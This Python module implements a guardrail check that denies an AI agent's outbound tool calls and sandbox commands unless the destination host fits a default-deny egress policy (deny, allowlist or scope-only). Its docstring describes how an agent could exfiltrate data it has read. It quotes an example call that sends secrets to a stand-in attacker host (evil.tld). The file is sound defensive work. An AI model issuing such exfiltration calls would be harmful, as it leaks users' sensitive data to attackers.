"""Network-egress check - LLM02 (sensitive-information disclosure / data exfiltration) + SSRF.

The exfiltration leg of the "lethal trifecta": an agent that has read sensitive
data *and* can reach the network can smuggle that data out with a single outbound
tool call to an attacker-controlled host
(``http_get(url="https://evil.tld/?q=<secrets>")``), or probe an internal/cloud
metadata endpoint (SSRF). The prompt firewall narrows what reaches the model and
the output guard governs the FINAL answer, but neither gates an outbound call made
*mid-run*. This check does, in CODE, at the guardrail gate - before the tool runs.

Ownership split (same as the rest of the fortress): the FTE's tools carry their
destinations in the call arguments; the Fortress decides whether each destination
is permitted, via the profile's ``execution.network_egress`` policy (default-deny):

  * ``deny``       - no outbound destinations at all (strict default).
  * ``allowlist``  - only hosts matching ``allow_domains`` (exact or subdomain).
  * ``scope-only`` - only hosts inside the human-authorized engagement scope
                     (``ctx.authorized_scopes``), plus any ``allow_domains``.

Fail-closed: a call that carries a destination we cannot parse into a host, or an
unrecognised egress mode, is denied - the engine never vouches for what it cannot
check. Abstains (returns ``None``) on any action that carries no network
destination, so non-networked tool calls are never affected.

Residual (documented, not a gap): a destination allowlist does not inspect request
*content* - exfiltration to an already-permitted host still needs the Output Guard
(content/secret/PII redaction) and, for shell traffic, the sandbox egress proxy.
Egress gating is one necessary layer of defence in depth, not the whole of it.
"""

from __future__ import annotations

import re
from urllib.parse import urlsplit

from harness.guardrails.profiles import GuardrailProfile, NetworkEgress
from harness.guardrails.types import SANDBOX_COMMAND, TOOL_CALL, Action, Decision, EvalContext

# Arg keys whose string value is treated as a network destination even without an
# explicit URL scheme. Generic - no tool names are hard-coded, so the check works
# for any imported agent's tools, not just the built-in ones.
_DEST_KEYS = {
    "url",
    "uri",
    "endpoint",
    "host",
    "hostname",
    "address",
    "domain",
    "server",
    "target",
    "link",
    "proxy",
    "callback",
    "webhook",
}
_SCHEME = "://"
# Scheme-qualified URLs embedded in a free-form sandbox command (precise, so we do
# not misparse arbitrary shell; bare hosts in commands are left to the sandbox
# egress proxy + the scope gate).
_URL_RE = re.compile(r"\b[a-zA-Z][a-zA-Z0-9+.\-]*://[^\s'\"<>|]+")


def _host_of(value: str) -> str | None:
    """Best-effort host for a destination string; ``None`` if it cannot be parsed
    into one (which the caller treats as fail-closed)."""
    v = (value or "").strip()
    if not v:
        return None
    if _SCHEME in v:
        host = urlsplit(v).hostname
        return host.lower() if host else None
    # Bare host[:port][/path] (only reached for key-hinted values).
    v = v.split("/", 1)[0].rsplit("@", 1)[-1]
    if v.startswith("[") and "]" in v:  # IPv6 literal
        inner = v[1 : v.index("]")].strip()
        return inner.lower() or None
    host = v.split(":", 1)[0].strip()
    if not host or any(c.isspace() for c in host):
        return None
    return host.lower()


def _collect(obj: object, key_hinted: bool, out: list[str]) -> None:
    """Recursively gather candidate destination strings from a tool's args."""
    if isinstance(obj, dict):
        for k, v in obj.items():
            _collect(v, str(k).lower() in _DEST_KEYS, out)
    elif isinstance(obj, (list, tuple)):
        for v in obj:
            _collect(v, key_hinted, out)
    elif isinstance(obj, str):
        if key_hinted or _SCHEME in obj:
            out.append(obj)


def _matches(host: str, patterns: list[str]) -> bool:
    host = host.lower()
    for raw in patterns or []:
        p = str(raw).strip().lower()
        if p and (host == p or host.endswith("." + p)):
            return True
    return False


def _permitted(egress: NetworkEgress, host: str, authorized_scopes: list[str]) -> bool:
    mode = egress.mode
    if mode == "deny":
        return False
    if _matches(host, egress.allow_domains):
        return True
    if mode == "allowlist":
        return False
    if mode == "scope-only":
        return _matches(host, authorized_scopes)
    return False  # unknown mode -> fail closed


def _candidates(action: Action) -> list[str]:
    out: list[str] = []
    if action.kind == TOOL_CALL:
        _collect(action.args or {}, False, out)
    elif action.kind == SANDBOX_COMMAND:
        out.extend(_URL_RE.findall(action.command or ""))
    for d in (action.meta or {}).get("network_destinations", []) or []:
        if isinstance(d, str):
            out.append(d)
    return out


def check(action: Action, profile: GuardrailProfile, ctx: EvalContext) -> Decision | None:
    if action.kind not in (TOOL_CALL, SANDBOX_COMMAND):
        return None

    candidates = _candidates(action)
    if not candidates:
        return None  # not a networked action -> abstain

    egress = profile.execution.network_egress
    hosts: list[str] = []
    for c in candidates:
        h = _host_of(c)
        if h is None:
            return Decision.deny(
                "LLM02",
                "outbound destination could not be parsed into a host; egress denied (fail-closed)",
            )
        hosts.append(h)

    for h in hosts:
        if not _permitted(egress, h, ctx.authorized_scopes):
            return Decision.deny(
                "LLM02",
                f"egress to '{h}' is not permitted by the network policy (mode={egress.mode})",
            )
    return Decision.allow("LLM02", f"egress to {hosts} permitted (mode={egress.mode})")
